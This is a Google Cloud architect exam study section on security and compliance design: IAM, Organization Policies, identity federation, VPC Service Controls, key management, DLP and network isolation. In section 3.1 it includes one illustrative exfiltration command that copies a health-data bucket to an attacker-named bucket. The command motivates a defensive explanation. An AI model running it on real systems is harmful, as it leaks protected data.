# Section 3: Designing for Security and Compliance (`~17.5%` Exam Weight)

**Navigation**: [Skill Playbook (`SKILL.md`)](../../SKILL.md) · [Decision Taxonomy (`taxonomy.md`)](../../taxonomy.md) · [Prev: Section 2 — Managing and Provisioning](../02-managing-and-provisioning/index.md) · [Adversarial Clinic (`03-security-vpc-sc-iam.md`)](../../decks/clinics/03-security-vpc-sc-iam.md) · [Next: Section 4 — Analyzing and Optimizing Processes](../04-analyzing-and-optimizing-processes/index.md)

Section 3 (`~17.5%` of exam score) evaluates defense-in-depth Zero Trust engineering on Google Cloud. Passing PCA candidates cleanly separate **who can authenticate** (Cloud Identity, Workforce/Workload Identity Federation), **what actions are authorized** (IAM Allow, IAM Deny, PAM), **what resource configurations are legal** (Organization Policies), **where sensitive APIs and data can move** (VPC Service Controls), and **who holds cryptographic custody** (CMEK, Cloud HSM, Cloud EKM, Sensitive Data Protection).

---

## 1. Official Blueprint Objective Breakdown (`3.1` – `3.4`)

| Objective | Principal-Architect Engineering Scope | Google Cloud Control-Plane Anchors |
| :--- | :--- | :--- |
| **`3.1` Designing for security** | Enforce least-privilege identity and keyless federation; layer inherited Organization Policies and IAM Deny guardrails; build context-aware VPC Service Controls data perimeters; protect ingress edges, secrets, and encryption keys. | Resource Manager Hierarchy, IAM (`Allow`, `Deny`, `Conditions`), Privileged Access Manager (PAM), Workload/Workforce Identity Federation, Organization Policy Service, VPC Service Controls, Cloud KMS/HSM/EKM, Cloud Armor, IAP, Secret Manager, Security Command Center (SCC). |
| **`3.2` Designing for compliance** | Scope regulated cardholder/health/sovereign workloads (`PCI-DSS`, `HIPAA`, `GDPR`, `FedRAMP`, `SOX`) into dedicated Folders/Projects so out-of-scope microservices avoid audit drag; enforce personnel residency, WORM audit logs, and reversible/irreversible PII de-identification. | Assured Workloads, Sensitive Data Protection (DLP), Cloud Audit Logs + GCS Bucket Lock, `constraints/gcp.resourceLocations`, Access Transparency & Access Approval. |
| **`3.3` Verifying security posture and threat detection** | Continuously scan for misconfigurations, public storage buckets, leaked credentials, container CVEs, toxic permission combinations, and active runtime exfiltration attempts. | Security Command Center (`Security Health Analytics`, `Event Threat Detection`, `Container Threat Detection`, `Attack Path Simulation`), Cloud Asset Inventory. |
| **`3.4` Enforcing network and workload isolation** | Replace legacy IP/network-tag perimeter trust with IAM-governed firewall tags, Identity-Aware Proxy TCP/HTTPS tunnels, Confidential Computing memory encryption, and private Google API VIPs. | Hierarchical & Network Firewall Policies with **Secure Tags**, Identity-Aware Proxy (IAP), `restricted.googleapis.com` (`199.36.153.4/30`), Confidential VMs & Confidential GKE Nodes. |

---

## 2. Resource Hierarchy, IAM Evaluation & Keyless Federation

![Enterprise Google Cloud Organization hierarchy combining inherited IAM Allow, IAM Deny guardrails, Organization Policies, and Privileged Access Manager — Labels: Organization Node (example.com) — Org Policies + IAM Deny Guardrails, Folder: Production (VPC-SC + Assured Workloads), Folder: Non-Production / Sandbox, Cloud Identity / Workforce Pool, Organization Policies, Privileged Access Manager, Host Project (net-prod), Service Project (app-prod), Central Logging & KMS Project, Dev / Staging Projects, Identity, Resource, JIT Admin, Networking, Workloads, Security, Dev, Group Roles](../../images/resource-hierarchy-iam.webp "Resource Hierarchy & IAM Governance: Enterprise Google Cloud Organization hierarchy combining inherited IAM Allow, IAM Deny guardrails, Organization Policies, and Privileged Access Manager")
<!-- image-meta: {"file":"../../images/resource-hierarchy-iam.webp","skill":"gcert-pca","section":"Resource Hierarchy & IAM Governance","width":1920,"height":1120,"caption":"Enterprise Google Cloud Organization hierarchy combining inherited IAM Allow, IAM Deny guardrails, Organization Policies, and Privileged Access Manager","labels":["Organization Node (example.com) — Org Policies + IAM Deny Guardrails","Folder: Production (VPC-SC + Assured Workloads)","Folder: Non-Production / Sandbox","Cloud Identity / Workforce Pool","Organization Policies","Privileged Access Manager","Host Project (net-prod)","Service Project (app-prod)","Central Logging & KMS Project","Dev / Staging Projects","Identity","Resource","JIT Admin","Networking","Workloads","Security","Dev","Group Roles","Constraints","JIT Breakglass","Subnet IAM"],"license":"CC-BY-4.0","attribution":"CC-BY-4.0 - Matthew Parrott / PossumTech Laboratories, LLC"} -->

### 2.1 Four Distinct Governance Planes ([Hierarchy](../../reference/security/resource-hierarchy-and-org-policy.md) & [IAM Reference](../../reference/security/iam-access-control.md))

1. **IAM Allow Policies (Additive Union Inheritance)**:
   - Granted to **Google Groups** (synced from Active Directory / Okta via Google Cloud Directory Sync or SCIM—never bind roles directly to individual user emails!) or **dedicated per-workload custom Service Accounts** (never rely on default Compute Engine / App Engine `Editor` service accounts).
   - Because IAM Allow is **additive downward** (`Org -> Folder -> Project -> Resource`), an `Owner` or `Storage Admin` binding at the Organization level cannot be revoked at a child Project using Allow policies alone.
2. **IAM Deny Policies (Explicit Veto Precedence)**:
   - Evaluated **before** IAM Allow policies at every level of the hierarchy. If an IAM Deny rule matches a principal and permission (unless exempted by a principal/tag condition), access is **unconditionally denied** even if the principal holds `roles/owner`.
3. **Privileged Access Manager (PAM)**:
   - Eliminates standing `Admin` bindings for production troubleshooting or break-glass incidents. Engineers request **just-in-time (JIT), time-bounded role elevation** backed by mandatory justification, peer/manager approval workflows, and full Cloud Audit Log trails.
4. **Organization Policy Constraints (Configuration Guardrails — Not Principal Permissions)**:
   - Govern *what resource states may exist*, regardless of who invokes the API (`roles/owner` still cannot create a public VM IP if blocked by Org Policy!):
     - `constraints/compute.vmExternalIpAccess` — Deny public external IPs across all VMs (allowlisting only designated NAT/bastion instances if ever needed, though IAP eliminates bastions).
     - `constraints/iam.disableServiceAccountKeyCreation` — Block user-managed JSON service account keys enterprise-wide.
     - `constraints/iam.allowedPolicyMemberDomains` — Prevent accidental sharing of resources with `@gmail.com` or external corporate domains.
     - `constraints/gcp.resourceLocations` — Lock data-bearing compute and storage creation strictly to approved sovereign regions (e.g., `in:eu-locations`).
     - `constraints/storage.uniformBucketLevelAccess` & `constraints/storage.publicAccessPrevention` — Eliminate legacy object ACLs and block `allUsers` / `allAuthenticatedUsers` bucket exposure.

### 2.2 Eliminating Long-Lived Credentials (Federation Decision Table)

| Caller Identity & Location | Winning Zero-Key Pattern | Why Static Keys / Wrong Federation Fails |
| :--- | :--- | :--- |
| Workload running **inside Google Cloud** (GKE Pod, Cloud Run revision, GCE VM) | **GKE Workload Identity Federation for GKE** (maps K8s `ServiceAccount` directly to IAM principal / GCP SA) or attached per-service GCP Service Account | Mounting exported JSON service account keys inside Kubernetes `Secrets` creates permanent exfiltration and 90-day manual rotation toil. |
| Workload running **outside Google Cloud** (AWS EC2/EKS IAM role, Azure Managed Identity, GitHub Actions / GitLab OIDC, on-prem SPIFFE/Vault/ADFS) | **Workload Identity Federation (WIF)** via Security Token Service (STS) short-lived federated OAuth tokens | Provisioning user-managed JSON keys (`gcloud iam service-accounts keys create`) violates zero-key security posture and `iam.disableServiceAccountKeyCreation`. |
| **Human employees / contractors** authenticating via corporate Okta / Entra ID / SAML / OIDC **without** provisioning Google Cloud Identity accounts | **Workforce Identity Federation** | Workload Identity Federation is for *machine/application* workloads, whereas Workforce Identity Federation maps *human browser/CLI workforce* sessions and group claims directly into IAM and Console access. |
| Developer running `gcloud` locally needing temporary elevated service-account testing | **Service Account Impersonation** (`--impersonate-service-account`, `roles/iam.serviceAccountTokenCreator`) | Downloading a shared JSON key file onto developer laptops defeats individual user audit attribution and leaks credentials if a laptop is compromised. |

---

## 3. VPC Service Controls, Cryptography & Sensitive Data Protection

![Defense-in-depth data protection pairing VPC Service Controls perimeters, context-aware ingress/egress rules, Sensitive Data Protection, and Cloud KMS CMEK/EKM — Labels: Untrusted / External Context, VPC Service Controls Security Perimeter (restricted.googleapis.com), Authorized Corp Engineer, Stolen Service Account Key, VPC-SC Ingress / Egress Rules, Protected BigQuery & GCS, Sensitive Data Protection, Cloud KMS / HSM / EKM, Security Command Center, ACM Policy, Blocked!, Boundary, Protected API, DLP/SDP, Encryption, SecOps, Passes ACM, 403 VPC-SC](../../images/vpc-service-controls-kms.webp "Zero-Trust Data Perimeter & Encryption: Defense-in-depth data protection pairing VPC Service Controls perimeters, context-aware ingress/egress rules, Sensitive Data Protection, and Cloud KMS CMEK/EKM")
<!-- image-meta: {"file":"../../images/vpc-service-controls-kms.webp","skill":"gcert-pca","section":"Zero-Trust Data Perimeter & Encryption","width":1920,"height":1120,"caption":"Defense-in-depth data protection pairing VPC Service Controls perimeters, context-aware ingress/egress rules, Sensitive Data Protection, and Cloud KMS CMEK/EKM","labels":["Untrusted / External Context","VPC Service Controls Security Perimeter (restricted.googleapis.com)","Authorized Corp Engineer","Stolen Service Account Key","VPC-SC Ingress / Egress Rules","Protected BigQuery & GCS","Sensitive Data Protection","Cloud KMS / HSM / EKM","Security Command Center","ACM Policy","Blocked!","Boundary","Protected API","DLP/SDP","Encryption","SecOps","Passes ACM","403 VPC-SC","Allowed","Tokenize","CMEK Wrap","Audit Logs"],"license":"CC-BY-4.0","attribution":"CC-BY-4.0 - Matthew Parrott / PossumTech Laboratories, LLC"} -->

### 3.1 Zero-Trust Data Exfiltration Defense ([VPC Service Controls Reference](../../reference/security/vpc-service-controls-perimeters.md))

IAM alone cannot stop an attacker who steals a valid `Storage Admin` token (or a malicious insider using personal GCP projects) from running `gcloud storage cp gs://prod-phi-bucket/* gs://attacker-external-bucket/`. **VPC Service Controls (VPC-SC)** builds a context-aware API perimeter around Google-managed multi-tenant services (`BigQuery`, `Cloud Storage`, `Spanner`, `Vertex AI`, `Cloud KMS`, `Secret Manager`):

- **Restricted VIP (`restricted.googleapis.com` -> `199.36.153.4/30`)**: Route private VPC DNS (`*.googleapis.com` CNAME) to `restricted.googleapis.com` so workstations and VMs without internet access can *only* reach services supported by VPC Service Controls, preventing exfiltration over non-VPC-SC APIs (`private.googleapis.com` `199.36.153.8/30` exposes APIs outside VPC-SC coverage).
- **Dry-Run Mode First**: Before enforcing a perimeter on brownfield production projects, deploy in **Dry-Run Mode** and analyze VPC-SC violation logs in Cloud Audit Logs (`VPC Service Controls Troubleshooter`) to catch undocumented cross-project pipelines without causing an outage.
- **Ingress & Egress Rules vs. Perimeter Bridges**: Prefer granular **Ingress / Egress Rules** (scoped by identity, source project/VPC/Access Level, target service, and method) over legacy **Perimeter Bridges** (which create broad bidirectional sharing across entire projects in two perimeters). Pair with **Access Context Manager (ACM)** to require corporate-managed Chrome Enterprise / Endpoint Verification devices and corporate source IPs.

### 3.2 Encryption Key Custody & De-Identification Matrices ([Cloud KMS Reference](../../reference/security/cloud-kms-and-cmek.md))

| Compliance Requirement | Encryption / Key Custody Mechanism | Operational Trade-Off |
| :--- | :--- | :--- |
| Standard encryption at rest with zero key-management overhead | **Google-owned and Google-managed encryption keys (GMEK)** | Automatic AES-256 envelope encryption; customer cannot trigger cryptographic shred or set custom key rotation cadences. |
| Regulator requires customer-controlled rotation schedules, location pinning, and immediate cryptographic revocation ("crypto-shredding") | **Cloud KMS Software CMEK** (centralized in a dedicated Security/KMS project; Separate `cloudkms.admin` from `cloudkms.cryptoKeyEncrypterDecrypter`!) | Disabling/destroying a CMEK key version immediately renders encrypted BigQuery/GCS/PD data unreadable. |
| Mandate requires **FIPS 140-3 Level 3** hardware cryptographic module validation (`DRM`, financial root CA, HIPAA/PCI hardware mandate) | **Cloud HSM** (managed HSM-backed CMEK keys inside Cloud KMS) | Higher per-key-version cost; Google still hosts the physical HSM cluster inside Google data centers. |
| Sovereign mandate stipulates **encryption keys must never reside inside Google Cloud** and customer must retain unilateral physical/third-party vault cutoff | **Cloud External Key Manager (Cloud EKM)** (integrating Thales, Fortanix, HashiCorp Vault over public TLS or private **EKM via VPC**) | External key manager downtime directly causes Google Cloud data-plane read/write unavailability (`availability risk` must be accepted by stakeholders). |
| Encrypt data **in use inside RAM** so hypervisor/host memory scraping cannot read cleartext secrets or PHI | **Confidential VMs / Confidential GKE Nodes** (AMD SEV-SNP / Intel TDX hardware memory encryption) | Zero application code changes required (unlike full enclave SDK rewrites), slight machine-family selection constraints. |

| Sensitive Data Protection (`DLP`) Scenario | De-Identification Transformation | Why It Wins |
| :--- | :--- | :--- |
| Replace SSNs or credit-card numbers while **preserving exact character length/format** for legacy database schemas **AND allowing reversible re-identification** by authorized fraud teams | **Deterministic Format-Preserving Encryption (`CryptoReplaceFfxFpeConfig`)** with KMS-wrapped surrogate key | Keeps `16-digit` / `XXX-XX-XXXX` schema validity, maintains referential join equality across tables, and supports KMS-gated decryption. |
| Join user records across BigQuery datasets on `patient_id` or `email` **without ever recovering the original PII** (one-way pseudonymization) | **Cryptographic Hashing (`CryptoHashConfig` HMAC-SHA256)** | Preserves join keys deterministically while making reversal computationally infeasible. |
| Strip free-text PII (`PERSON_NAME`, `PHONE_NUMBER`) from unstructured clinical notes or LLM prompts before training | **InfoType Redaction / InfoType Replacement (`[PERSON_NAME]`)** | Works cleanly on unstructured text where relational joins and reversal are unnecessary. |
| Anonymize longitudinal medical event dates while preserving exact day-intervals between patient visits (`visit_2 - visit_1`) | **Date Shifting (`DateShiftConfig`)** keyed per `patient_id` | Shifts every record for the same patient by a consistent secret random offset so clinical survival/interval analytics remain accurate. |

---

## 4. Network Isolation, Secure Tags & Compliance Scoping

- **Secure Tags vs. Legacy Network Tags**: Legacy Compute Engine network tags are plain strings editable by anyone with `compute.instances.setMetadata` (VM instance admins), allowing a compromised developer to tag a VM `allow-internet` and bypass firewall intent. **IAM-governed Resource Manager Secure Tags** deployed inside **Hierarchical / Network Firewall Policies** require explicit `resourcemanager.tagUser` IAM bindings managed by central InfoSec.
- **Identity-Aware Proxy (IAP) Eliminates Bastion Public IPs**: Never expose port `22` (SSH) or `3389` (RDP) to `0.0.0.0/0`—or even run public jump hosts. Configure **IAP TCP Forwarding** (`allow ingress from 35.235.240.0/20` to target VMs + grant `roles/iap.tunnelResourceAccessor` with ACM device context + **OS Login** `roles/compute.osLogin` with 2FA).
- **PCI-DSS & Regulated Scope Minimization**: Isolate cardholder-data processing (`CDE`) into a **dedicated PCI Folder and dedicated Service/Standalone Project** with tokenization at the ingress edge so 95% of retail microservices (catalog, recommendations, loyalty) process only surrogate tokens and remain **out of PCI-DSS audit scope**. For strict US government (`FedRAMP High`, `IL4`, `CJIS`) or EU sovereign personnel-access and key controls, provision environments inside **Assured Workloads**.

---

## 5. Constraint-Keyword -> Google-Recommended Architecture Trigger Table

| Exam Scenario Qualifier / Constraint Keyword | Winning Google Cloud Architecture | Plausible Runner-Up (Why It Loses) |
| :--- | :--- | :--- |
| *"Prevent data exfiltration from BigQuery and Cloud Storage even if an attacker compromises a valid `Owner` / `Admin` credential"* | **VPC Service Controls Perimeter + `restricted.googleapis.com` + Access Context Manager** | **IAM Deny Policy or Private Google Access alone** (A stolen valid identity using allowed methods from an external GCP project still succeeds without a VPC-SC perimeter boundary). |
| *"GitHub Actions / AWS EKS workload must write artifacts to Google Cloud without storing or rotating static credentials"* | **Workload Identity Federation (WIF)** + Organization Policy `constraints/iam.disableServiceAccountKeyCreation` | **JSON Service Account Key stored in Secret Manager / GitHub Secrets** (Still creates a static long-lived bearer key vulnerable to exfiltration). |
| *"5,000 external contractors in Okta need temporary Google Cloud Console & CLI access without creating Cloud Identity user licenses"* | **Workforce Identity Federation** mapped to Okta OIDC/SAML group claims | **Workload Identity Federation** (Designed for machine/application workloads, not interactive human Console users). |
| *"Block any engineer—even Project Owners—from creating Compute Engine VMs with external public IP addresses"* | **Organization Policy `constraints/compute.vmExternalIpAccess` set to `Deny All`** | **VPC Firewall Rule denying `0.0.0.0/0` ingress** (Does not stop the public IP from being allocated on the NIC or outbound exfiltration over direct internet egress). |
| *"Grant on-call SREs `Cloud SQL Admin` only for 2 hours during P1 incidents with mandatory manager approval and audit trail"* | **Privileged Access Manager (PAM) Entitlement** | **IAM Condition with static `request.time < timestamp(...)` edited manually** (High manual toil, no built-in self-service request/approval workflow). |
| *"Ensure even an Organization Admin cannot grant `storage.objects.delete` on regulated WORM compliance buckets, and block premature deletion strictly"* | **IAM Deny Policy** (blocks permission regardless of Allow) + **Cloud Storage Retention Policy with Bucket Lock** | **Custom IAM Allow Role omitting `delete`** (Additive `Storage Admin` inherited from parent Folder/Org overrides custom Allow role). |
| *"Sovereign regulator mandates encryption keys must physically remain in the bank's on-premises HSM and never enter Google servers"* | **Cloud External Key Manager (Cloud EKM) via VPC** | **Cloud HSM** (FIPS 140-3 L3 hardware, but physically hosted inside Google Cloud facilities). |
| *"SSH/RDP into private Compute Engine VMs with zero public IPs, zero VPN client requirement, and 2FA corporate device verification"* | **Identity-Aware Proxy (IAP) TCP Forwarding (`35.235.240.0/20`) + OS Login (`2FA`) + Access Context Manager** | **Bastion host VM with static external IP** (Expands attack surface, requires patching/hardening a public SSH endpoint). |
| *"De-identify `customer_ssn` before loading into BigQuery so analysts can join across tables AND compliance officers can reverse tokens when subpoenaed"* | **Sensitive Data Protection (`CryptoReplaceFfxFpeConfig` deterministic format-preserving encryption wrapped by Cloud KMS)** | **`CryptoHashConfig` SHA-256** (Irreversible one-way hash—fails the legal re-identification requirement) or **Redaction** (Destroys cross-table join capability). |
| *"Firewall rules on Shared VPC must bind to workload tiers in a way that Service Project VM admins cannot spoof or modify"* | **Hierarchical / Network Firewall Policies using IAM-governed Resource Manager Secure Tags** | **Legacy VPC Firewall Rules with Compute Network Tags** (Any principal able to edit VM instance metadata can attach arbitrary network tags). |
| *"Protect public Global External Application LB against Layer-7 DDoS, SQLi/XSS OWASP Top 10, and credential-stuffing bots"* | **Google Cloud Armor** (preconfigured OWASP WAF rules + Adaptive Protection + rate-based ban) | **VPC Network Firewall Rules** (Operate at L3/L4 packet headers only; cannot inspect HTTPS decrypted payloads, URLs, or OWASP signatures). |
| *"Enforce FedRAMP High / HIPAA / EU Data Boundary with guaranteed US-person / EU-resident Google support access controls"* | **Assured Workloads Folder** (auto-configures CMEK, `gcp.resourceLocations`, Access Transparency, and personnel support controls) | **Manual regional selection during VM creation** (No preventive control against out-of-region API calls or support-staff residency enforcement). |

---

## 6. Distractor Trap Clinic ("Why Plausible Option B Fails on Google's Exam")

1. **Trap: Trying to "Subtract" an Inherited IAM Allow Role at a Child Project**
   - *Plausible Distractor*: *"Remove `roles/editor` from the `pci-prod` project's IAM policy so the central DevOps group (granted `roles/editor` at the Organization node) loses write access to `pci-prod`."*
   - *Why It Fails*: Effective IAM Allow policy is the **union** of policies on the resource and all ancestors (`Org ∪ Folder ∪ Project ∪ Resource`). You cannot remove an inherited Allow binding on a child node; you must either **move the binding down** to only Non-Production folders (least privilege) or attach an **IAM Deny Policy** when enforcing an immutable veto.
2. **Trap: Using `private.googleapis.com` Inside a Strict VPC Service Controls Perimeter**
   - *Plausible Distractor*: *"Configure Private DNS for `*.googleapis.com` pointing to `private.googleapis.com` (`199.36.153.8/30`) to prevent data exfiltration from isolated VMs."*
   - *Why It Fails*: `private.googleapis.com` routes to **all** Google APIs, including services *not* protected by VPC Service Controls (creating side-channel exfiltration paths). High-security VPC-SC architectures must point DNS to **`restricted.googleapis.com` (`199.36.153.4/30`)**, which exposes *only* VPC-SC-compliant APIs.
3. **Trap: Placing Cloud KMS Keys in the Same Project (and Same Admin Role) as Encrypted Data**
   - *Plausible Distractor*: *"Create the CMEK key ring inside the BigQuery analytics project and grant the Data Engineering team `roles/owner` on the project."*
   - *Why It Fails*: Violates separation of duties. If a single compromised project `Owner` controls both data and KMS keys, they can decrypt, re-grant, or destroy keys unilaterally. Centralize Cloud KMS key rings in a **dedicated Security/KMS Project** where central InfoSec holds `roles/cloudkms.admin` and service agents receive only `roles/cloudkms.cryptoKeyEncrypterDecrypter`.
4. **Trap: Storing Service Account JSON Keys Inside Secret Manager Instead of Eliminating Keys**
   - *Plausible Distractor*: *"Export a Service Account JSON key, store it in Secret Manager, and write a Cloud Function to rotate it every 30 days for an AWS workload calling BigQuery."*
   - *Why It Fails*: Even when vaulted and rotated, a static exported private key can be copied during its 30-day window. Whenever the caller supports OIDC/AWS/Azure/K8s tokens (or runs natively on GCP), **Workload Identity Federation** eliminates user-managed keys completely.
5. **Trap: Confusing Organization Policies with IAM Policies**
   - *Plausible Distractor*: *"Create a custom IAM role excluding `compute.addresses.create` to enforce `no external VM IPs` across all project Owners."*
   - *Why It Fails*: Project `Owners` and `Compute Admins` retain underlying permissions unless you refactor every role in the org. **Organization Policy Constraints** restrict the *resource configuration plane* independently of IAM bindings.

---

## 7. Tier-4 Reference Chapters & Clinic Drills

### Linked Reference Corpus (`reference/`)
- [Google Cloud Resource Hierarchy (Organizations, Folders & Projects)](../../reference/security/resource-hierarchy-and-org-policy.md)
- [IAM Allow, Deny Policies & Principal Access Control](../../reference/security/iam-access-control.md)
- [VPC Service Controls Perimeters, Bridges & Ingress/Egress Rules](../../reference/security/vpc-service-controls-perimeters.md)
- [Cloud Key Management Service (CMEK, Cloud HSM & Cloud EKM)](../../reference/security/cloud-kms-and-cmek.md)
- [Shared VPC Host and Service Project Architecture](../../reference/networking/shared-vpc-topology.md)
- [Private Service Connect (PSC) Endpoints, Backends & Service Attachments](../../reference/networking/private-service-connect.md)
- [Choosing a Cloud Load Balancer (Global vs. Regional, L7 vs. L4)](../../reference/networking/cloud-load-balancing-selection.md)

### Domain Adversarial Clinic
- Drill zero-trust VPC-SC, IAM Deny/PAM, WIF, and CMEK/EKM traps in [`03-security-vpc-sc-iam.md`](../../decks/clinics/03-security-vpc-sc-iam.md).
